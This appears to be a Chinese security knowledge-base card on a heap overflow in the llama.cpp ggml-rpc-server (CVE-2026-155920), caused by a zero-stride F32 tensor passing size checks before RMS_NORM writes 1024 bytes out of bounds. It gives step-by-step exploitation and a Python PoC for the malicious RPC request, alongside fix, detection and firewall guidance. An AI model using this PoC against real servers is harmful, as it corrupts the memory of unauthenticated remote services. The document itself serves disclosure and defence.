---
id: binary-pwn-ggml-rpc-f32-zero-stride-rms-norm-dst-nb-unchecked-heap-overflow
title: 'llama.cpp ggml-rpc-server F32 零步幅张量 + RMS_NORM 目标 nb[0] 不被内核读取：rpc_tensor_nbytes 只算 4 字节放行 rpc_in_buffer，memcpy 1024 字节写穿 16KB 堆缓冲区（CVE-2026-155920，PR #34105 未覆盖）'
type: scenario
domain: binary
path: binary/pwn
technique: ggml-rpc-f32-zero-stride-rms-norm-dst-nb-unchecked-heap-overflow
tags:
- pwn
- llama-cpp
- ggml-rpc
- rms-norm
- f32
- tensor
- oob-write
- heap-overflow
- unauthenticated
- cve-2026-155920
cve:
- CVE-2026-155920
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: 'llama.cpp b12658 至 b13467（CVE 描述所标提交区间；截至 2026-12-19 上游 PR #34105、#35110 均未合并）'
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:27:42+08:00'
  notes: '已对照原文与图 01/15/20/25 核对：CVE 号、b12658–b13467 受影响区间（图 01 CVE 页面原文）、CVSS 4.0 9.3 与 CWE-1284、机制、PoC 与实测输出一致；PR #34105/#35110 未合并状态与原文一致。'
url: /docs/binary/pwn/binary-pwn-ggml-rpc-f32-zero-stride-rms-norm-dst-nb-unchecked-heap-overflow/
draft: false
kb_aliases:
- CVE-2026-155920
- GHSA-q78j-7p3f-mfmm
- GGML_OP_RMS_NORM 堆越界写
- F32 零步幅张量堆溢出
- ggml_compute_forward_rms_norm_f32 目标 nb 未校验
- blck_size=1 nbytes 公式绕过
- llama.cpp ggml-rpc 1024 字节堆写
- 'PR #34105 未覆盖 F32'
- 目标张量 nb[0]=0 越界写
- 零步幅 RMS_NORM
---

## 一句话结论

`ggml-rpc-server` 的 `blck_size == 1` 尺寸公式给了另一条零步幅越界路：F32 张量（`type_size=4`）设 `nb[0]=0`、`data=base+0x4000-4` 时，`rpc_tensor_nbytes()` 按 `type_size + (ne[0]-1)*nb[0]` 只算出 4 字节，`rpc_in_buffer(buffer, base+0x3ffc, 4)` 合法通过；内核 `ggml_compute_forward_rms_norm_f32()` 只断言源张量 `nb[0]==sizeof(float)`，不校验目标张量的 `nb[0]`，在其余维 `ne=1` 时 `y=dst->data`，`memcpy(y, x, 256*4)` 加 `ggml_vec_scale_f32` 直接写 1024 字节，1020 字节越出 16 KB 缓冲区（ASAN `WRITE of size 1024`；Debug 构建 `free(): invalid size` → SIGABRT）。PR #34105 的 `blck_size > 1` 条件放过这条 F32 路径，只有 #35110 的无条件 `nb[0] < type_size` 检查能拦住（CVE-2026-155920）。

## 原理

- **同 CVE 的另一条路径**：与 Q8_0 零步幅越界同属 CVE-2026-155920（见 [[binary-pwn-ggml-rpc-zero-stride-tensor-nbytes-bypass-dup-oob-rw]]），但走 `blck_size == 1` 的 nbytes 公式与 `RMS_NORM(24)` 算子，写放大到 1024 字节。
- **`rpc_tensor_nbytes()` 的 `blck_size == 1` 分支**：`n = ggml_type_size(type) + (uint64_t)(ne[0]-1)*nb[0]`，再对 i=1..3 累加 `(ne[i]-1)*nb[i]`。F32 `ne=[256,1,1,1]`、`nb=[0,0,0,0]` → `n = 4 + 255*0 = 4`（其余维 `ne[i]-1=0`，不贡献）。
- **4 字节校验真实执行但仍被绕过**：`nbytes=4 > 0`，所以 `deserialize_tensor()` 的 `rpc_in_buffer(buffer, tensor->data, nbytes)` 真的执行了；把 `data` 设成 `base+0x4000-4`（16 KB 缓冲区最后 4 字节）就落在 `[base, base+0x4000]` 内 → 通过；随后 `result->nb[i] = wire nb[i]`、`result->data = tensor->data` 原样保存。校验只覆盖 4 字节。
- **内核不看目标 `nb`**：`ggml_compute_forward_rms_norm_f32<FUSE_OP>()`（ops.cpp L4255）只断言 `ggml_are_same_shape(src0, dst)` 和 `src0->nb[0] == sizeof(float)`（源正常），没有断言目标步长；`ne01=ne02=ne03=1` 时 `i01=i02=i03=0`，`y = (float *)((char *)dst->data + 0*nb1 + 0*nb2 + 0*nb3) = dst->data`，随后 `memcpy(y, x, ne00*sizeof(float))`（256*4=1024 字节）与 `ggml_vec_scale_f32(ne00, y, scale)` 都在 `dst->data` 原地写 1024 字节。
- **结果**：从 `base+0x3ffc` 起写 1024 字节 → 4 字节界内、1020 字节写到 16 KB 缓冲区之外。ASAN：`heap-buffer-overflow ... WRITE of size 1024 at ... located 0 bytes after 16384-byte region`（栈 `ggml_compute_forward_rms_norm_f32<...> ggml/src/ggml-cpu/ops.cpp:4313` ← `ggml_backend_cpu_graph_compute` ← `rpc_server::graph_compute`）；不带 ASAN 的 Debug 构建随后 `free(): invalid size`，进程 SIGABRT。
- **为什么 PR #34105 拦不住**：该 PR 只在 `ggml_blck_size(type) > 1` 时检查 `nb[0] < ggml_type_size(type)`；F32 的 `blck_size == 1`，整段检查被跳过，F32 场景在 p34105 上照样触发 ASAN `WRITE of size 1024`。PR #35110 改为 `if (!empty && tensor->nb[0] < ggml_type_size(type))`（去掉 blck_size 限制），F32 请求被拒，日志 `[deserialize_tensor] tensor 'dst_rms_norm' (op RMS_NORM, type f32) has nb[0] = 0 smaller than type size (4)`。
- **走到内核的前提（均已满足）**：`ne[0]=256` 是 `blck_size=1` 的倍数；元素数不溢出；`op=RMS_NORM(24) < GGML_OP_COUNT`；目标与源 shape 相同；`op_params` 前 4 字节是 `eps=1e-5f`（断言 `eps >= 0.0f`）；源张量 `ne=[256,1,1,1]`、`nb=[4,1024,1024,1024]`、`data=base` 本身合法（`nbytes=4+255*4=1024`，`rpc_in_buffer(base, 1024)` 通过）；两张量都挂 `ALLOC_BUFFER` 句柄，节点 id 引用目标张量、`src` 排在前面。
- **影响**：未认证远程可把 256 个 F32（源经 RMSNorm 缩放后的值，1024 字节）写到 16 KB 缓冲区后紧邻的堆区；原文实测效果是 ASAN 报错 / Debug 构建 `free(): invalid size` 后 SIGABRT，未给出 RCE 实证。CVE 页面把技术影响标为远程代码执行（CVSS 4.0 9.3，CWE-1284）。

## 触发条件

- 受影响区间（b12658–b13467）的 `ggml-rpc-server`，50052 端口对攻击者可达（与 Q8_0 零步幅卡相同：无认证 TCP、`-H 0.0.0.0` 或容器/内网暴露）。
- 先 `ALLOC_BUFFER(0)` 得 16 KB 缓冲区（大小可自选）与 handle，`BUFFER_GET_BASE(3)` 得 `base`。
- `GRAPH_COMPUTE(10)` 中放两个 F32 张量（`type=0`）与一个引用目标的节点：
  - 源（id=1）：`ne=[256,1,1,1]`、`nb=[4,1024,1024,1024]`、`data=base`；
  - 目标（id=2）：`ne=[256,1,1,1]`、`nb=[0,0,0,0]`、`op=24(RMS_NORM)`、`op_params=1e-5f`、`flags=16`、`src=[1]`、`data=base+size-4`。
- 节点 id 列表 = 目标张量 id（如 `[2]`），张量按拓扑顺序（源在前）；两边 `buffer` 都填 `ALLOC_BUFFER` 返回的句柄。
- 目标缓冲区末尾之后是正常 glibc 堆布局（越界写破坏 chunk 元数据，后续 `free()` 检出不合法 size）。

## 利用步骤

1. TCP 连接 50052；`HELLO(14)` 确认服务版本；`ALLOC_BUFFER(0)` body `struct.pack('<IQ', 0, 0x4000)` 得 `handle, actual_size=0x4000`；`BUFFER_GET_BASE(3)` 得 `base`。
2. 组装 `GRAPH_COMPUTE(10)`（620 字节）：`struct.pack('<IQI', 0, 0, 1) + struct.pack('<Q', 2) + struct.pack('<I', 2) + src + dst`；`src` 为合法 F32，`dst` 为 `nb=[0,0,0,0]`、`data=base+0x4000-4` 的 RMS_NORM 张量。
3. 发送（不期待回复），再发 `DEVICE_COUNT(15)` 探测：b13467 的 ASAN 构建报 `WRITE of size 1024` 并退出；Debug 构建随后 `free(): invalid size`、SIGABRT。
4. 对照：同一请求在 p34105（只补 `blck_size > 1`）上仍崩；在 p35110 上被拒（`nb[0] = 0 smaller than type size (4)`），服务端存活。

## PoC

复用主卡的 `pack_tensor` / `call` 线格式 helper：

```python
f32 = lambda tid, ne, nb, **kw: pack_tensor(tid, 0, handle, ne, nb, **kw)
src = f32(1, (256,1,1,1), (4,1024,1024,1024), data=base, name=b'src_f32')
dst = f32(2, (256,1,1,1), (0,0,0,0), op=24, op_params=struct.pack('<f', 1e-5),
          flags=16, src=[1], data=base + 0x4000 - 4, name=b'dst_rms_norm')
body = struct.pack('<IQI', 0, 0, 1) + struct.pack('<Q', 2) + struct.pack('<I', 2) + src + dst
call(s, 10, body, reply=False)   # GRAPH_COMPUTE：RMS_NORM 写 1024B 到 base+0x3ffc
```

## 变体与关联

- **与主卡对比**：同 CVE、同为 `nb[0]` 极小使 `rpc_tensor_nbytes()` 算小；但主卡靠 `nbytes==0` 完全跳过检查、靠 DUP 的 `type_size` 34 字节拷贝；本卡 `nbytes=4` 仍走了 `rpc_in_buffer`，靠 `blck_size==1` 公式把 256 个 F32 算成 4 字节 + RMS_NORM 不读目标 `nb[0]` 直接写 `ne00*4`。
- **修复覆盖差异**：PR #34105 只检查 `blck_size > 1`，F32 路径不修；PR #35110 的无条件 `nb[0] < type_size` 才同时覆盖两卡。
- **同类面**：任何 `blck_size==1` 且按 `ne00*sizeof(float)` 直接写 `dst->data` 的算子都值得按同样思路核对（原文只实测 RMS_NORM）。
- **其它 nbytes==0 校验绕过点**（空张量 / 零字节 view / `view_src->data==nullptr`）见主卡「变体与关联」。
- **检测与守卫**见 [[defense-detection-ggml-rpc-graph-compute-tensor-nb0-entry-guard]]（`scan_graph_body` 对 `dst_rms_norm` 报 `nb[0]=0 < type_size=4`）。

## 检测与防御

- **修复**：应用 PR #35110（无条件 `nb[0] < ggml_type_size(type)` 拒绝）而非只打 #34105；同时收紧 `nbytes==0 && data != 0` 的 `rpc_in_buffer` 与 `rpc_check_view`。
- **入口检测**：F32 的 `type_size=4`，`GRAPH_COMPUTE` 的 `rpc_tensor` 里非空张量 `nb[0] < 4`（0/1/2/3）即报警；`scan_graph_body()` 实测对 `f32_zero_rms` 报 `tensor[1] 'dst_rms_norm' op=24 type=F32 ne=[256, 1, 1, 1] nb=[0, 0, 0, 0] nb[0]=0 < type_size=4`；守卫代理命中即断开客户端。
- **日志**：p35110 构建输出 `[deserialize_tensor] tensor 'dst_rms_norm' (op RMS_NORM, type f32) has nb[0] = 0 smaller than type size (4)`；未补丁版本无日志，表现是 `free(): invalid size` / SIGABRT / SIGSEGV 与 50052 上的可疑短连接。
- **网络隔离**：只对推理节点放行 50052（`iptables -A INPUT -p tcp --dport 50052 ! -s 10.0.0.5 -j DROP`）；默认 `127.0.0.1` 不对外。
- **边界**：`eps` 为负会触发 `GGML_ASSERT(eps >= 0.0f)`；源/目标 shape 不同或源 `nb[0] != 4` 会被断言拦下；原文未构造 RCE，实测边界为堆写破坏后的 SIGABRT。
